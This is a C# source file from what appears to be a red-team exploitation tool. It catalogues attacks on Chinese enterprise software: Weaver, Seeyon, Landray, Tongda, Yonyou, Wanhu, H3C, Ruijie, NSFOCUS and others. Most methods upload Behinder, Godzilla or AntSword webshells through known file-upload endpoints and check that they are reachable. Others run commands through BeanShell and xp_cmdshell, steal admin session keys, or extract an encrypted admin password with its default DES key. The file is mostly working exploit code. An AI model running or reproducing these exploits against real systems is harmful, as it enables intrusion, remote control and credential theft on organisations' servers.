using System.Text;
using System.Text.RegularExpressions;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class RedteamCatalog
{
    private static async Task<PocOutcome> EcologyUploadAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var fileName = PocText.Token(5) + ".jsp";
        var headers = PocRules.Headers("User-Agent", MacAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundary6XgyjB6SeCArD3Hc");
        var upload = await execution.SendAsync("POST", "/page/exportImport/uploadOperation.jsp", EcologyBody(fileName, shell), headers).ConfigureAwait(false);
        var check = upload.StatusCode == 200
            ? await execution.GetAsync("/page/exportImport/fileTransfer/" + fileName).ConfigureAwait(false) : upload;
        var matched = upload.StatusCode == 200 && check.StatusCode == 200 && !ReferenceEquals(upload, check);
        return await UploadOutcomeAsync(execution, shell, upload, check, matched,
            matched ? "泛微 uploadOperation 冰蝎 JSP 已上传并可访问" : "uploadOperation 实际上传或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> QuickLoginAttackAsync(PocExecution execution)
    {
        var result = await QuickLoginAsync(execution).ConfigureAwait(false);
        var outcome = PocOutcome.From(result.Matched, result.Matched ? "VerifyQuickLogin 实际返回管理员 sessionkey" : "VerifyQuickLogin 未返回有效管理员 sessionkey", result.Response);
        outcome.Data["sessionkey"] = result.Session;
        return outcome;
    }

    private static async Task<PocOutcome> H3cCvmAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var fileName = PocText.Token(5) + ".jsp";
        var headers = PocRules.Headers("User-Agent", MacAgent, "Content-Range", "bytes 0-10/20");
        var upload = await execution.SendAsync("POST", H3cPath(fileName), shell, headers).ConfigureAwait(false);
        var check = upload.StatusCode == 200 ? await execution.GetAsync("/cas/js/lib/buttons/" + fileName).ConfigureAwait(false) : upload;
        var matched = upload.StatusCode == 200 && check.StatusCode == 200 && !ReferenceEquals(upload, check);
        return await UploadOutcomeAsync(execution, shell, upload, check, matched,
            matched ? "H3C CVM 冰蝎 JSP 已上传并可访问" : "H3C CVM 实际上传或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> HuatianAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var result = await HuatianAsync(execution, shell).ConfigureAwait(false);
        var matched = result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "华天动力冰蝎 JSP 已写入并可访问" : "华天动力路径发现、写入或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> LandrayAdminAttackAsync(PocExecution execution)
    {
        var response = await execution.SendAsync("POST", "/sys/ui/extend/varkind/custom.jsp", LandrayPropertiesBody,
            PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 6.1; Win64; x64)", "Content-Type", Form)).ConfigureAwait(false);
        var password = execution.Capture("password = .+", response.Text, 0);
        var matched = response.StatusCode == 200 && password.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "已从 admin.properties 实际提取加密密码" : "未能从 admin.properties 提取 password", response);
        outcome.Data["password"] = password;
        outcome.Data["default_des_key"] = "kmssAdminKe";
        outcome.Data["decrypt_url"] = "https://www.qtool.net/des";
        return outcome;
    }

    private static async Task<PocOutcome> LandrayTreeAttackAsync(PocExecution execution)
    {
        var command = execution.Command();
        var response = await execution.SendAsync("POST", "/data/sys-common/treexml.tmpl", LandrayTreeBody(command),
            PocRules.Headers("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) ", "Content-Type", Form)).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains("公式运行时返回了空值，所以无法校验返回值类型", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "蓝凌 treexml 非交互命令请求获得预期响应" : "蓝凌 treexml 命令请求未获得预期响应", response);
        outcome.Data["command"] = command;
        outcome.Data["payload"] = LandrayTreeBody(command);
        outcome.Data["echo"] = "false";
        return outcome;
    }

    private static async Task<PocOutcome> NsfocusAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.PhpGodzilla;
        var result = await NsfocusAsync(execution, shell).ConfigureAwait(false);
        var matched = result.First.StatusCode == 200 && result.First.Text.Contains("NSFOCUS", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && !ReferenceEquals(result.First, result.Upload);
        var outcome = await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "NSFOCUS 哥斯拉 PHP 已写入并通过 header_main.php 访问" : "NSFOCUS 三阶段写入或访问失败", "哥斯拉", "pass").ConfigureAwait(false);
        outcome.Data["key"] = "key";
        outcome.Data["encryption"] = "php_xor_base64";
        outcome.Data["cookie"] = NsfocusCookie;
        return outcome;
    }

    private static async Task<PocOutcome> RuijieAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.PhpBehinder;
        var fileName = PocText.Token(4) + ".php";
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=--------801303113");
        var upload = await execution.SendAsync("POST", "/ddi/server/fileupload.php", RuijieBody(fileName, shell), headers).ConfigureAwait(false);
        var check = await execution.GetAsync("/ddi/server/upload/" + fileName, headers).ConfigureAwait(false);
        return await UploadOutcomeAsync(execution, shell, upload, check, check.StatusCode == 200,
            check.StatusCode == 200 ? "锐捷 NBR 冰蝎 PHP 上传后可访问" : "锐捷 NBR webshell 实际不可访问", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> SeeyonAjaxAttackAsync(PocExecution execution)
    {
        var result = await SeeyonAjaxAsync(execution).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 500 && result.Code && result.Check.Text.Contains("java.lang.NullPointerException", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "ajax.do 冰蝎 JSPX 写入后返回预期 NPE" : "ajax.do 实际写入或 JSPX 检查失败", result.Check);
        outcome.Data["upload_status"] = result.Upload.StatusCode.ToString();
        outcome.Data["webshell"] = execution.Url("/seeyon/PeiQi.jspx");
        outcome.Data["shell_type"] = "冰蝎";
        outcome.Data["password"] = "rebyond";
        return outcome;
    }

    private static async Task<PocOutcome> SeeyonWpsAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var fileName = PocText.Token(8) + ".jsp";
        var result = await SeeyonWpsAsync(execution, fileName, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "wpsAssistServlet 冰蝎 JSP 上传后可访问" : "wpsAssistServlet 实际上传或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> Tongda2016AttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.PhpGodzilla;
        var fileName = PocText.Token(4);
        var result = await Tongda2016Async(execution, fileName, shell).ConfigureAwait(false);
        var matched = result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        var outcome = await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "通达 2016 哥斯拉 PHP 上传后可访问" : "通达 2016 入口、上传或访问失败", "哥斯拉", "pass").ConfigureAwait(false);
        outcome.Data["key"] = "key";
        return outcome;
    }

    private static async Task<PocOutcome> TongdaIncludeAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.PhpBehinder;
        var result = await TongdaIncludeAsync(execution, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("OK", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "通达文件包含中的冰蝎 PHP 可访问" : "通达上传、路径解析或包含访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> WangkangAttackAsync(PocExecution execution)
    {
        const string shell = "<?php eval($_POST[1]); ?>";
        var result = await WangkangAsync(execution, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("SSLVPN_Resource", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "网康蚁剑 PHP 写入后可访问" : "网康命令请求或 webshell 访问失败", "蚁剑", "1").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> WanhuControllerAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.WanhuGodzillaJsp;
        var result = await WanhuControllerAsync(execution, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.FileName.Length > 0 && result.Check.StatusCode == 200
            && !ReferenceEquals(result.Upload, result.Check);
        var outcome = await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "万户 fileUpload.controller 哥斯拉 JSP 上传后可访问" : "万户上传、文件名解析或访问失败", "哥斯拉", "pass").ConfigureAwait(false);
        outcome.Data["encryption"] = "JAVA_AES_RAW";
        return outcome;
    }

    private static async Task<PocOutcome> WanhuSmartAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var result = await WanhuSmartAsync(execution, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.FileName.Length > 0 && result.Check.StatusCode == 200
            && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "万户 smartUpload 冰蝎 JSP 上传后可访问" : "万户 smartUpload 上传、文件名解析或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> GrpProxyAttackAsync(PocExecution execution)
    {
        var database = await GrpProxySendAsync(execution, "select db_name()").ConfigureAwait(false);
        var dbName = execution.Capture("COLUMN1=\"([^\"]+)\"", database.Text);
        if (database.StatusCode != 200 || dbName.Length == 0) return PocOutcome.No("未能从 Proxy 实际读取 db_name", database);
        string[] setup = ["use master", "exec sp_configure 'show advanced options',1", "reconfigure", "exec sp_configure 'xp_cmdshell',1"];
        var responses = new List<Infrastructure.NativeHttpResponse>();
        foreach (var query in setup) responses.Add(await GrpProxySendAsync(execution, query).ConfigureAwait(false));
        var command = execution.Command();
        var response = await GrpProxySendAsync(execution, "exec xp_cmdshell \"" + command.Replace("\"", "\\\"", StringComparison.Ordinal) + "\"").ConfigureAwait(false);
        responses.Add(response);
        var rows = Regex.Matches(response.Text, "<ROW output=\"([^\"]+)\"", RegexOptions.CultureInvariant, TimeSpan.FromSeconds(2));
        var output = rows.Count > 0 ? string.Join(Environment.NewLine, rows.Select(match => match.Groups[1].Value)) : response.Text;
        var matched = responses.All(item => item.StatusCode == 200);
        var outcome = PocOutcome.From(matched, matched ? "Proxy 已完成 xp_cmdshell 配置并收到命令请求响应" : "Proxy 配置或命令请求中存在非 HTTP 200 响应", response);
        outcome.Data["db_name"] = dbName;
        outcome.Data["command"] = command;
        outcome.Data["command_output"] = PocText.Excerpt(output);
        outcome.Data["setup_status"] = string.Join(",", responses.Select(item => item.StatusCode));
        return outcome;
    }

    private static async Task<PocOutcome> GrpUploadAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var fileName = PocText.Token(4) + ".jsp";
        var result = await GrpUploadAsync(execution, fileName, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("parent.showSucceedMsg()", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "GRP-U8 冰蝎 JSP 上传后可访问" : "GRP-U8 实际上传或访问失败", "冰蝎", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> NcUploadAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var result = await NcUploadAsync(execution, shell, false).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Check.StatusCode == 200 && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "NC 冰蝎 head.jsp 上传后可访问" : "NC 实际上传或访问失败", "冰蝎", "rebeyond").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> NcRceAttackAsync(PocExecution execution)
    {
        var command = execution.Command();
        var body = "bsh.script=print(\"$\");exec(\"" + command.Replace("\\", "\\\\", StringComparison.Ordinal).Replace("\"", "\\\"", StringComparison.Ordinal) + "\");print(\"$\");";
        var response = await execution.SendAsync("POST", "/servlet//~ic/bsh.servlet.BshServlet", body, FormHeaders(FirefoxAgent)).ConfigureAwait(false);
        var output = execution.Capture(@"\$([^$]+)\$", response.Text);
        var matched = response.StatusCode == 200 && output.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "NC BeanShell 返回一次非交互命令输出" : "NC BeanShell 未返回可提取的 $...$ 命令输出", response);
        outcome.Data["command"] = command;
        outcome.Data["command_output"] = output;
        outcome.Data["payload"] = body;
        return outcome;
    }

    private static async Task<PocOutcome> KsoaAttackAsync(PocExecution execution)
    {
        var shell = RedteamPayloads.JspBehinder;
        var fileName = PocText.Token(8) + ".jsp";
        var result = await KsoaAsync(execution, fileName, shell).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Path.Length > 0 && result.Check.StatusCode == 200
            && !ReferenceEquals(result.Upload, result.Check);
        return await UploadOutcomeAsync(execution, shell, result.Upload, result.Check, matched,
            matched ? "KSOA 冰蝎 JSP 上传后可访问" : "KSOA 上传、路径提取或访问失败", "冰蝎3", "rebeyond").ConfigureAwait(false);
    }
}
